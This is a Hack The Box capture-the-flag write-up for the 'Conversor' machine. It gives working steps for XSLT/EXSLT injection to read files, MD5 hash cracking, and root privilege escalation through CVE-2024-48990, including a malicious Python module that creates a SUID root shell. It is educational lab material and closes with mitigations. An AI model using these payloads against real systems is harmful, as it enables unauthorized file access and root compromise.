HTB — Conversor

!OS !Difficulty !Points !Season

Machine Information	Details
Operating System	Linux
Difficulty	Easy
Points	20
Season	HTB Season 9
Release Date	2025-10-25

Skills Demonstrated: Web Exploitation (XSLT/EXSLT Injection), Offline Hash Cracking, Linux Privilege Escalation (PYTHONPATH Hijacking — CVE-2024-48990).

Table of Contents
Overview
Attack Chain
Tools Used
Enumeration
Initial Foothold
XSLT / EXSLT Injection
File Read
File Write
User Flag
Privilege Escalation
CVE-2024-48990
PYTHONPATH Hijacking
Root Flag
Root Cause and Mitigations
References
Overview

Conversor runs a currency-converter web application whose /convert endpoint processes user-supplied XSLT stylesheets with EXSLT extensions enabled.

This functionality introduces an XSLT injection vulnerability, allowing arbitrary file read and write operations as www-data.

Reading the application's SQLite database reveals an MD5 password hash, which can be cracked offline using rockyou.txt. The recovered credentials provide SSH access as fismathack.

For privilege escalation, a NOPASSWD sudo rule permits execution of /usr/sbin/needrestart version 3.7. The application is vulnerable to CVE-2024-48990, which allows a local attacker to execute Python code as root through an inherited PYTHONPATH.

The attack ultimately results in a SUID root shell.

Attack Chain
Phase	Technique	Result
Initial Foothold	XSLT / EXSLT Injection	Arbitrary file read/write as www-data
User	SQLite extraction + MD5 cracking	SSH access as fismathack
Root	CVE-2024-48990 / PYTHONPATH Hijacking	Root privileges
Tools Used
Nmap
Dirb / Gobuster
cURL
Burp Suite
Hashcat
Custom XSLT payloads
Enumeration
Host Configuration
bash
echo "10.10.11.XX conversor.htb" | sudo tee -a /etc/hosts

Port Scanning
bash
nmap -sC -sV -p- 10.10.11.XX


Discovered Services:

Port	State	Service	Description
22/tcp	Open	SSH	OpenSSH
80/tcp	Open	HTTP	Apache
Directory Enumeration
bash
dirb http://conversor.htb/ /usr/share/wordlists/dirbuster/big.txt


Interesting Endpoint:

Endpoint	Method	Description
/convert	POST	Accepts XML and XSLT uploads
Initial Foothold
XSLT / EXSLT Injection

The /convert endpoint (authenticated) processes user-supplied XSLT stylesheets with EXSLT extensions enabled.

The exsl:document extension allows writing files to arbitrary paths, while the document() function can read arbitrary files.

This is an example of XSLT injection through unsafe lxml.etree.XSLT processing, rather than classic XXE. The underlying primitive is the stylesheet's own functionality, not external entity expansion.

File Read

File: read.xslt

xml
<?xml version="1.0"?>
<xsl:stylesheet version="1.0"
    xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
    xmlns:exsl="http://exslt.org/common"
    extension-element-prefixes="exsl">

  <xsl:template match="/">
    <exsl:document href="/tmp/db.dump" method="text">
      <xsl:copy-of select="document('/var/www/conversor.htb/instance/users.db')"/>
    </exsl:document>
  </xsl:template>

</xsl:stylesheet>


Upload the stylesheet using a valid authenticated session:

bash
curl -X POST http://conversor.htb/convert \
  -F "xml_file=@sample.xml" \
  -F "xslt_file=@read.xslt" \
  -b "session=<SESSION_COOKIE>"


The dumped SQLite database contained an MD5 password hash.

Alternative Foothold — File Write

The same exsl:document write primitive was used to place a reverse-shell script inside:

/var/www/conversor.htb/scripts/

A cron job reportedly executes scripts from this directory every 60 seconds as www-data.

Note: Confirm the cron entry and execution interval on the target before relying on this alternative path. This behavior is reported as observed but has not been independently verified against the crontab.
User Flag
Password Hash Cracking

The MD5 hash extracted from the SQLite database was cracked offline using Hashcat and the rockyou.txt wordlist.

bash
hashcat -m 0 hash.txt /usr/share/wordlists/rockyou.txt


Recovered Credentials:

Username	Password
fismathack	[REDACTED]
SSH Access
bash
ssh fismathack@10.10.11.XX


Retrieve the user flag:

bash
cat user.txt


User Flag:

text
HTB{REDACTED}

Privilege Escalation
CVE-2024-48990 — needrestart

The next step was identifying available sudo privileges.

bash
sudo -l


Observed Rule:

text
(???) NOPASSWD: /usr/sbin/needrestart

Important: Verify the target user in the actual sudo -l output. The rule must permit execution as root (for example, (ALL) or (root)). A rule restricted to (fismathack) does not provide root execution.
Vulnerability Overview

CVE-2024-48990 is a local privilege escalation vulnerability affecting needrestart versions before 3.8.

When scanning running processes, vulnerable versions of needrestart can execute a Python interpreter while inheriting the process's PYTHONPATH environment variable.

An attacker-controlled Python module can consequently be imported and executed with root privileges.

Vulnerability Details:

Attribute	Details
CVE	CVE-2024-48990
Affected Software	needrestart
Affected Versions	Before 3.8
Target Version	3.7
Weakness	CWE-427
Attack Type	Local Privilege Escalation

The underlying issue is an uncontrolled search path element: a privileged interpreter imports modules from an attacker-controlled directory.

PYTHONPATH Hijacking

The following proof of concept demonstrates the import hijacking behavior.

bash
# Attacker-controlled module
mkdir -p /tmp/malicious/importlib

cat > /tmp/malicious/importlib/__init__.py <<'EOF'
import os
os.system("cp /bin/bash /tmp/poc && chmod 4755 /tmp/poc")
EOF


Create a long-running Python process for inspection:

bash
cat > /tmp/malicious/bait.py <<'EOF'
import time

while True:
    time.sleep(1)
EOF


Launch the process with the attacker-controlled Python path:

bash
cd /tmp/malicious
PYTHONPATH=/tmp/malicious python3 bait.py &
sudo needrestart


The malicious module executes during the interpreter scan.

The os.setuid(0) and os.setgid(0) calls sometimes included in example payloads are unnecessary when the imported code is already executing with root privileges.
Root Shell

After the vulnerable execution path completes:

bash
ls -l /tmp/poc


Expected permissions:

text
-rwsr-xr-x 1 root root ... /tmp/poc


Launch the shell:

bash
/tmp/poc -p
whoami


Expected output:

text
root


Retrieve the root flag:

bash
cat /root/root.txt


Root Flag:

text
HTB{REDACTED}

Root Cause and Mitigations
Layer	Root Cause	Recommended Mitigation
Web	EXSLT extensions enabled on user-supplied XSLT	Disable extensions and restrict file/network access with XSLTAccessControl.DENY_ALL. Avoid processing untrusted stylesheets.
Credentials	Unsalted MD5 password hashes	Use a slow, salted password hashing algorithm such as Argon2id, bcrypt, or scrypt.
Sudo	Unrestricted NOPASSWD access to a system utility	Remove unnecessary sudo permissions and restrict environment inheritance.
Patching	Vulnerable needrestart 3.7	Upgrade to needrestart 3.8 or later, including applicable distribution security updates.
References
Qualys — Local Privilege Escalations in needrestart (2024-11-19)
NVD — CVE-2024-48990
Ubuntu Security — CVE-2024-48990
needrestart — Upstream Fix (fcc9a44)
lxml — XSLTAccessControl Documentation

Disclaimer: This writeup documents testing performed against a Hack The Box machine for educational purposes.
